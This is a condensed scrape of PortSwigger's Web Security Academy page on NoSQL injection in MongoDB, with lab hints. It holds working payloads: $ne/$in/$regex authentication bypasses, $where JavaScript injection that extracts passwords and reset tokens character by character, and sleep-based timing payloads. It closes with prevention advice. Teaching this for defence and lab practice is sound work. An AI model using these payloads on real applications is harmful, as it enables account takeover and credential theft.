---
title: "NoSQL injection (Web Security Academy topic + labs)"
author: PortSwigger Web Security Academy
url: https://portswigger.net/web-security/nosql-injection
date_scraped: 2026-11-28
platform: portswigger
disclosed_report: none
bounty: not stated
vuln_class: nosqli
---

<!-- Raw scraped text below. Public reference. The spine. Candidate #01 (covers labs 02/03/04). -->

# NoSQL injection (PortSwigger)

NoSQLi = attacker interferes with the queries an app makes to a NoSQL database. Can: bypass auth, extract/edit data, DoS, execute code on the server. NoSQL stores data in a non-SQL format, many query languages, fewer relational constraints. Focus = MongoDB (most popular).

## Two types
- **Syntax injection** - break the NoSQL query syntax and inject your own payload (methodology like SQLi, but query languages/structures vary).
- **Operator injection** - use NoSQL query operators to manipulate queries.

## NoSQL syntax injection
Detect by breaking the query syntax: submit fuzz strings / special chars that trigger a DB error or detectable behavior. Use chars relevant to the target API language.

### Detecting syntax injection in MongoDB
Shop app: `?category=fizzy` -> Mongo query `this.category == 'fizzy'`. Fuzz string for MongoDB:
```
'"`{
;$Foo}
$Foo \xYZ
```
URL-encoded: `category='%22%60%7b%0d%0a%3b%24Foo%7d%0d%0a%24Foo%20%5cxYZ%00`. A change from the original response = possibly not sanitized. NOTE: adapt fuzz to the context (JSON property form: `'\"`{\r;$Foo}\n$Foo \\xYZ\u0000`) or you only trigger validation errors.

**Which chars are processed:** inject a single `'` -> `this.category == '''`. If the response changes = `'` broke the syntax. Confirm by escaping: `this.category == '\''` -> no syntax error = possibly injectable.

**Confirm conditional behavior:** send a false vs true condition - `' && 0 && 'x` vs `' && 1 && 'x`. Different behavior = the false condition impacts query logic = server-side query is affected.

**Override existing conditions:** inject an always-true JS condition `'||'1'=='1` -> `this.category == 'fizzy'||'1'=='1'` returns ALL items (incl. hidden categories). WARNING: an always-true condition can cause accidental data loss if the app reuses the input in an update/delete query.

**Null-char trick:** MongoDB may ignore chars after a null. `category=fizzy'%00` -> `this.category == 'fizzy'\u0000' && this.released == 1` drops the `released == 1` restriction (shows unreleased products).
(Lab APPRENTICE: Detecting NoSQL injection.)

## NoSQL operator injection
Operators specify conditions data must meet. MongoDB examples: `$where` (JS expression), `$ne` (not equal), `$in` (in array), `$regex` (regex match), `$gt`, `$exists`, `$eq`.

### Submitting operators
- JSON: nest as objects. `{"username":"wiener"}` -> `{"username":{"$ne":"invalid"}}`.
- URL params: `username=wiener` -> `username[$ne]=invalid`. If that fails: convert GET->POST, set `Content-Type: application/json`, put JSON in the body, inject operators there. (Burp "Content Type Converter" extension automates this.)

### Detecting operator injection (auth)
Login body `{"username":"wiener","password":"peter"}`:
- `{"username":{"$ne":"invalid"},"password":"peter"}` - tests if `$ne` is applied.
- **Auth bypass:** `{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}` - returns all creds where both != "invalid" -> logs in as the FIRST user.
- **Target an account:** `{"username":{"$in":["admin","administrator","superadmin"]},"password":{"$ne":""}}`.
(Lab APPRENTICE: bypass authentication. `{"$ne":""}` and `{"$regex":"admin.*"}` both work to select the admin.)

## Exploiting syntax injection to extract data (server-side JS)
Some operators/functions run limited JS: `$where`, `mapReduce()`. If the app uses them, inject JS to extract data.

### Exfiltrating in MongoDB
`?username=admin` -> `{"$where":"this.username == 'admin'"}`. Inject JS:
- `admin' && this.password[0] == 'a' || 'a'=='b` - returns 1st char of password (extract char by char).
- `admin' && this.password.match(/\d/) || 'a'=='b` - does the password contain digits?
(Lab PRACTITIONER: NoSQL injection to extract data.)

**Identify field names:** `admin' && this.password!='` vs `admin' && this.foo!='` - if `password` exists, response matches the existing-field (`username`) response, differs from the nonexistent-field (`foo`) response. Dictionary-attack field names, OR extract them char-by-char via operator injection (below).

## Exploiting operator injection to extract data
Even if the original query uses no JS operators, inject one yourself.

### Inject `$where`
Add `$where` as an extra param, send false vs true: `{"username":"wiener","password":"peter","$where":"0"}` vs `"$where":"1"`. Response difference = the `$where` JS is evaluated.

**Extract field names via keys():** `"$where":"Object.keys(this)[0].match('^.{0}a.*')"` - inspects the 1st field, returns 1st char of the field name -> extract char by char.
(Lab PRACTITIONER: extract unknown fields. Full: `"$where":"Object.keys(this)[1].match('^.{§§}§§.*')"` with 2 Intruder payload positions (char index + char), then `"$where":"this.TOKENNAME.match('^.{§§}§§.*')"` to extract the reset token.)

**Exfiltrate via $regex (no JS needed):** `{"username":"admin","password":{"$regex":"^.*"}}` (test) then `{"username":"admin","password":{"$regex":"^a.*"}}` - extract char by char by differential response.

## Timing-based injection
When errors don't change the response, use a conditional time delay.
1. Baseline the load time.
2. `{"$where": "sleep(5000)"}` causes a 5s delay on successful injection.
3. Slower response = success.
Conditional (delay if password starts with 'a'):
- `admin'+function(x){var waitTill = new Date(new Date().getTime() + 5000);while((x.password[0]==="a") && waitTill > new Date()){};}(this)+'` (busy-loop)
- `admin'+function(x){if(x.password[0]==="a"){sleep(5000)};}(this)+'`

## Prevention
- Sanitize/validate input with an allowlist of accepted characters.
- Parameterized queries, not concatenation.
- To prevent operator injection: allowlist of accepted keys.
